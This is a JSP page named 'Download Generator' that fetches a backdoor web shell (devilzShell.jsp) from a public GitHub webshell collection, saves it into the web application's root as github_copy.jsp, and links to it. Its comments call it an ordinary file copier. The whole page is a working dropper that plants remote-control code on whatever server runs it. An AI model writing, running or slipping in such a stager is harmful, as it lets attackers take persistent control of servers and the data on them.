<%@ page contentType="text/html" %>
<%@ page import="java.io.*,java.util.*,java.net.*,java.text.*,sun.misc.*,java.security.*,java.lang.*,java.lang.String" %>
<%
//
// Download Generator - Downloads github.jsp from GitHub and creates a copy
//

// Get the current directory and target file path
String currentDir = application.getRealPath("/");
String targetFile = currentDir + "github_copy.jsp";

// URL of the devilzShell.jsp on GitHub
String githubUrl = "https://raw.githubusercontent.com/tennc/webshell/master/Backdoor%20Dev%20Shells/Source/devilzShell.jsp";

try {
    // Create URL object
    URL url = new URL(githubUrl);

    // Open connection
    URLConnection connection = url.openConnection();

    // Set timeout (optional)
    connection.setConnectTimeout(10000); // 10 seconds
    connection.setReadTimeout(10000); // 10 seconds

    // Get input stream
    InputStream inputStream = connection.getInputStream();

    // Create output stream to write to target file
    FileOutputStream outputStream = new FileOutputStream(targetFile);

    // Buffer for reading data
    byte[] buffer = new byte[4096];
    int bytesRead;

    // Read from URL and write to file
    while ((bytesRead = inputStream.read(buffer)) != -1) {
        outputStream.write(buffer, 0, bytesRead);
    }

    // Close streams
    inputStream.close();
    outputStream.close();

    // Output success message
    out.println("<html><head><title>Download Generator</title></head><body>");
    out.println("<h2>Download Complete</h2>");
    out.println("<p>Successfully downloaded devilzShell.jsp from GitHub and saved as: <strong>" + targetFile + "</strong></p>");
    out.println("<p><a href='" + request.getRequestURI().replace(request.getServletPath(), "") + "github_copy.jsp'>View the downloaded file</a></p>");
    out.println("</body></html>");

} catch (Exception e) {
    // Handle any errors
    out.println("<html><head><title>Download Error</title></head><body>");
    out.println("<h2>Download Failed</h2>");
    out.println("<p>Error: " + e.getMessage() + "</p>");
    out.println("<p>Stack trace:</p>");
    out.println("<pre>");
    e.printStackTrace(new PrintWriter(out));
    out.println("</pre>");
    out.println("</body></html>");
}
%>
